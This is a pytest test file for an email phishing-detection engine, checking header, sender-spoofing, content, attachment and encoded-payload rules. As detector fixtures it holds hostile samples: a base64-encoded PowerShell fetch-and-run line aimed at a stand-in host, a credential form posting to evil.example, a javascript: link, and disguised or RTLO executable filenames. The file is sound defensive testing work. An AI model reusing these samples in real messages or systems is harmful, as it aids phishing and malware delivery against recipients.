'''Email rule tests: headers, sender reputation, content heuristics, attachments, encoded data.'''
import base64
from email.message import EmailMessage

import pytest

from hookguard.detection import DetectionEngine, EngineConfig
from hookguard.detection.base import VERDICT_RANK, safe_text
from hookguard.detection.config import load_defaults

PASS = ('Authentication-Results: mx.example.net; spf=pass smtp.mailfrom=company.com; '
        'dkim=pass header.d=company.com; dmarc=pass header.from=company.com')
RECEIVED = 'Received: from mail.company.com by mx.example.net; Tue, 1 Dec 2026 05:00:00 +0000'


@pytest.fixture
def engine():
    return DetectionEngine(EngineConfig(load_defaults()))


def mail(body='Hello there.', *, frm='Jane <jane@company.com>', extra=(PASS, RECEIVED),
         subject='Hi', ctype='text/plain'):
    headers = [f'From: {frm}', 'To: me@example.com', f'Subject: {subject}',
               'Message-ID: <1@company.com>', 'Return-Path: <jane@company.com>', *extra,
               f'Content-Type: {ctype}; charset=utf-8']
    return '\n'.join(headers) + '\n\n' + body


def scan(engine, raw):
    return engine.scan_email(raw, offline=True)


def codes(report):
    return {f.code for f in report.findings}


def at_least(report, verdict):
    return VERDICT_RANK[report.decision] >= VERDICT_RANK[verdict]


def with_attachment(filename, data=b'hello', *, frm='Jane <jane@company.com>', auth=None,
                    reply_to=None):
    msg = EmailMessage()
    msg['From'], msg['To'], msg['Subject'] = frm, 'me@example.com', 'Files'
    msg['Message-ID'] = '<2@company.com>'
    msg['Received'] = 'from mail.company.com by mx.example.net; Tue, 1 Dec 2026 05:00:00 +0000'
    msg['Authentication-Results'] = auth or PASS.split(': ', 1)[1]
    if reply_to:
        msg['Reply-To'] = reply_to
    msg.set_content('Please see the attachment.')
    msg.add_attachment(data, maintype='application', subtype='octet-stream', filename=filename)
    return msg.as_string()


# ---- baseline ---------------------------------------------------------------------------------
def test_ordinary_authenticated_mail_is_safe(engine):
    r = scan(engine, mail('Hi Sam, lunch at noon? https://maps.google.com/?q=cafe'))
    assert r.decision == 'Safe' and r.examined and r.findings == []


def test_empty_and_binary_input_are_not_examined(engine):
    assert scan(engine, '').examined is False
    assert scan(engine, '\x00\x01\x02' * 100).decision == 'Safe'


# ---- header analysis --------------------------------------------------------------------------
def test_spf_dkim_dmarc_failures_are_flagged(engine):
    bad = ('Authentication-Results: mx.example.net; spf=fail smtp.mailfrom=x.example; '
           'dkim=fail header.d=x.example; dmarc=fail header.from=company.com')
    r = scan(engine, mail(extra=(bad, RECEIVED)))
    titles = {f.title for f in r.findings}
    assert {'DMARC failure', 'SPF failure', 'DKIM failure'} <= titles


def test_softfail_is_a_weaker_signal(engine):
    soft = 'Authentication-Results: mx.example.net; spf=softfail; dkim=pass header.d=company.com; dmarc=pass'
    assert 'auth.softfail' in codes(scan(engine, mail(extra=(soft, RECEIVED))))


def test_missing_authentication_results_only_when_headers_exist(engine):
    assert 'auth.missing' in codes(scan(engine, mail(extra=(RECEIVED,))))
    body_only = scan(engine, 'Hello, please click https://example.com/x')
    assert not {c for c in codes(body_only) if c.startswith(('auth.', 'received.'))}


def test_only_the_top_authentication_results_header_is_trusted(engine):
    failing_top = (
        'Authentication-Results: mx.example.net; spf=fail; dkim=fail header.d=x.example; dmarc=fail',
        PASS,                      # a passing header further down must not rescue it
        RECEIVED,
    )
    assert 'auth.fail' in codes(scan(engine, mail(extra=failing_top)))
    passing_top = (
        PASS,
        'Authentication-Results: evil; spf=fail; dkim=fail; dmarc=fail',   # lower = older / forged
        RECEIVED,
    )
    assert 'auth.fail' not in codes(scan(engine, mail(extra=passing_top)))


def test_misaligned_envelope_and_from(engine):
    raw = mail(extra=('Authentication-Results: mx; spf=pass smtp.mailfrom=bulk.example', RECEIVED))
    raw = raw.replace('Return-Path: <jane@company.com>', 'Return-Path: <b@bulk.example>')
    assert 'auth.misaligned' in codes(scan(engine, raw))


def test_reply_to_mismatch_and_same_organisation(engine):
    diff = mail(extra=(PASS, RECEIVED, 'Reply-To: attacker@evil-mail.example'))
    assert 'reply_to.mismatch' in codes(scan(engine, diff))
    same = mail(extra=(PASS, RECEIVED, 'Reply-To: support@mail.company.com'))
    assert 'reply_to.mismatch' not in codes(scan(engine, same))


def test_missing_received_headers(engine):
    r = scan(engine, mail(extra=(PASS,)))
    assert 'received.missing' in codes(r)


def test_malformed_and_future_received_headers(engine):
    bad = 'Received: nonsense without a server or a date'
    assert 'received.malformed' in codes(scan(engine, mail(extra=(PASS, bad))))
    future = 'Received: from a by b; Mon, 1 Jan 2035 00:00:00 +0000'
    assert 'received.future' in codes(scan(engine, mail(extra=(PASS, future))))


# ---- sender reputation ------------------------------------------------------------------------
def test_free_mailbox_posing_as_executive(engine):
    r = scan(engine, mail(frm='"CEO John Smith" <john.smith@gmail.com>'))
    assert 'spoof.free_provider_title' in codes(r) and at_least(r, 'Suspicious')


def test_ordinary_person_on_gmail_is_not_flagged(engine):
    r = scan(engine, mail(frm='Jane Doe <jane.doe@gmail.com>'))
    assert 'spoof.free_provider_title' not in codes(r)


def test_display_name_that_contains_a_different_address(engine):
    r = scan(engine, mail(frm='"ceo@company.com" <x1@mailer.example>'))
    # configured as a Suspicious hard rule: strong evidence, but not conclusive on its own
    assert 'spoof.display_address' in codes(r) and r.decision == 'Suspicious'


def test_brand_in_display_name_on_unrelated_domain(engine):
    r = scan(engine, mail(frm='"PayPal Security Team" <alerts@random-mailer.example>'))
    assert 'spoof.brand_display' in codes(r)
    real = scan(engine, mail(frm='"PayPal" <service@paypal.com>'))
    assert 'spoof.brand_display' not in codes(real)


# ---- content heuristics -----------------------------------------------------------------------
@pytest.mark.parametrize('phrase', ['Immediate Action', 'Account Suspended', 'Verify Now',
                                    'Wire Transfer'])
def test_urgency_phrases(engine, phrase):
    r = scan(engine, mail(f'Please note: {phrase} is required today.'))
    assert 'urgency.keywords' in codes(r)


def test_urgency_needs_whole_phrases(engine):
    assert 'urgency.keywords' not in codes(scan(engine, mail('We reverify nothing. Wired money.')))


@pytest.mark.parametrize('greeting', ['Dear Customer,', 'dear user', 'Dear Valued Customer,',
                                      'Hello Sir/Madam'])
def test_generic_greetings(engine, greeting):
    assert 'greeting.generic' in codes(scan(engine, mail(f'{greeting}\nYour order shipped.')))


def test_personal_greeting_is_fine(engine):
    assert 'greeting.generic' not in codes(scan(engine, mail('Dear Alice,\nYour order shipped.')))


def test_link_text_vs_href_mismatch(engine):
    html = '<a href="http://evil.example/login">https://www.paypal.com/verify</a>'
    r = scan(engine, mail(html, ctype='text/html'))
    assert 'link_mismatch.text_vs_href' in codes(r) and r.decision == 'Phishing'


def test_matching_or_plain_link_text_is_not_a_mismatch(engine):
    ok = ('<a href="https://example.com/a">www.example.com</a> '
          '<a href="https://evil.example/">Click here</a> '
          '<a href="https://www.example.com/x">https://example.com/y</a>')
    assert 'link_mismatch.text_vs_href' not in codes(scan(engine, mail(ok, ctype='text/html')))


def test_script_href(engine):
    r = scan(engine, mail('<a href="javascript:alert(1)">open</a>', ctype='text/html'))
    assert 'link_mismatch.dangerous_href' in codes(r)


def test_embedded_login_form(engine):
    html = '<form action="http://evil.example"><input type="password" name="p"></form>'
    r = scan(engine, mail(html, ctype='text/html'))
    assert 'form.credentials' in codes(r)
    assert 'form.present' in codes(scan(engine, mail('<form><input name=q></form>', ctype='text/html')))


def test_links_in_the_body_get_the_url_rules(engine):
    r = scan(engine, mail('Sign in at http://paypal.com.evil.example/login now'))
    assert any(f.title.startswith('Link: ') for f in r.findings) and r.decision == 'Phishing'
    assert r.link_count == 1


# ---- attachments ------------------------------------------------------------------------------
@pytest.mark.parametrize('name', ['setup.exe', 'run.scr', 'payload.js', 'go.bat'])
def test_executable_attachments_are_flagged(engine, name):
    r = scan(engine, with_attachment(name))
    assert 'attachment.executable' in codes(r) and at_least(r, 'Suspicious')


@pytest.mark.parametrize('name', ['invoice.pdf.exe', 'Invoice.PDF.EXE', 'photo.jpg.scr',
                                  'report.docx.js', 'invoice.pdf.exe.'])
def test_double_extensions_are_phishing(engine, name):
    r = scan(engine, with_attachment(name))
    assert 'attachment.double_extension' in codes(r) and r.decision == 'Phishing'


def test_right_to_left_override_in_filename(engine):
    r = scan(engine, with_attachment('invoice\u202egpj.exe'))
    assert 'attachment.rtlo' in codes(r) and r.decision == 'Phishing'


def test_executable_hiding_under_a_harmless_name(engine):
    r = scan(engine, with_attachment('holiday.jpg', b'MZ\x90\x00\x03\x00\x00\x00'))
    assert 'attachment.disguised_executable' in codes(r) and r.decision == 'Phishing'


def test_macro_and_html_attachments(engine):
    assert 'attachment.macro' in codes(scan(engine, with_attachment('budget.xlsm')))
    assert 'attachment.html' in codes(scan(engine, with_attachment('login.html')))


@pytest.mark.parametrize('name', ['report.pdf', 'notes.txt.pdf', 'photo.jpg', 'archive.tar.gz'])
def test_harmless_attachments_are_not_flagged(engine, name):
    assert scan(engine, with_attachment(name)).findings == []


# ---- encoded content --------------------------------------------------------------------------
def test_base64_that_decodes_to_a_script(engine):
    blob = base64.b64encode(b'powershell -enc http://evil.example/p.ps1; Invoke-Expression').decode()
    r = scan(engine, mail(f'Reference: {blob}'))
    assert 'encoded.base64_payload' in codes(r)


def test_long_opaque_base64_block(engine):
    blob = base64.b64encode(bytes((i * 37 + 11) % 256 for i in range(120))).decode()
    assert any(c.islower() for c in blob) and any(c.isupper() for c in blob)
    assert 'encoded.base64' in codes(scan(engine, mail(f'Token: {blob}')))


def test_hex_escape_runs(engine):
    assert 'encoded.hex' in codes(scan(engine, mail('Run ' + r'\x68\x74\x74\x70\x3a\x2f\x2f\x65\x76\x69\x6c')))


def test_inline_images_and_tracking_urls_are_not_payloads(engine):
    img = base64.b64encode(bytes(range(256)) * 2).decode()
    html = f'<img src="data:image/png;base64,{img}"> Hi'
    assert 'encoded.base64' not in codes(scan(engine, mail(html, ctype='text/html')))
    token = base64.b64encode(bytes((i * 7) % 256 for i in range(150))).decode().replace('=', '')
    assert not {c for c in codes(scan(engine, mail(f'See https://example.com/t?x={token}')))
                if c.startswith('encoded.')}


# ---- combined / lists / safety ----------------------------------------------------------------
def test_full_phishing_message_hits_every_family(engine):
    raw = with_attachment('invoice.pdf.exe', frm='"CEO Jo" <jo@gmail.com>',
                          auth='mx; spf=fail; dkim=fail header.d=x.example; dmarc=fail',
                          reply_to='a@evil-mail.example')
    r = scan(engine, raw)
    assert r.decision == 'Phishing' and r.score >= 0.65
    assert {'attachment.double_extension', 'auth.fail', 'reply_to.mismatch',
            'spoof.free_provider_title'} <= codes(r)


def test_correlations_add_a_finding(engine):
    raw = mail('Verify now.', frm='"CEO Jo" <jo@gmail.com>')
    assert 'correlation.impersonation_with_pressure' in codes(scan(engine, raw))


def test_generic_greeting_plus_pressure_is_suspicious_but_either_alone_is_not(engine):
    both = scan(engine, mail('Dear Customer,\nVerify now to keep access.'))
    assert 'correlation.impersonal_with_pressure' in codes(both) and both.decision == 'Suspicious'
    assert scan(engine, mail('Dear Customer,\nYour parcel arrives Friday.')).decision == 'Safe'
    assert scan(engine, mail('Hi Sam,\nPlease verify now that the report is final.')).decision == 'Safe'


def test_sender_denylist(engine):
    engine.set_config(engine.config.with_list_entries('denylist', 'sender_domains', ['company.com']))
    r = scan(engine, mail())
    assert r.decision == 'Phishing' and r.listed == 'denylist'


def test_email_rule_toggle(engine):
    engine.set_rule_enabled('email.urgency', False)
    assert 'urgency.keywords' not in codes(scan(engine, mail('Verify now! Immediate action!')))


def test_report_is_json_serialisable_and_sanitised(engine):
    import json
    r = scan(engine, with_attachment('a\u202eb.exe'))
    data = json.loads(json.dumps(r.to_dict()))
    assert data['findings'] and '\u202e' not in json.dumps(data, ensure_ascii=False)


def test_safe_text_neutralises_control_and_bidi_characters():
    out = safe_text('a\u202eb\x00c\u200bd')
    assert '<U+202E>' in out and '<U+0000>' in out and '<U+200B>' in out
    assert safe_text('x' * 500).endswith('...') and len(safe_text('x' * 500)) <= 84
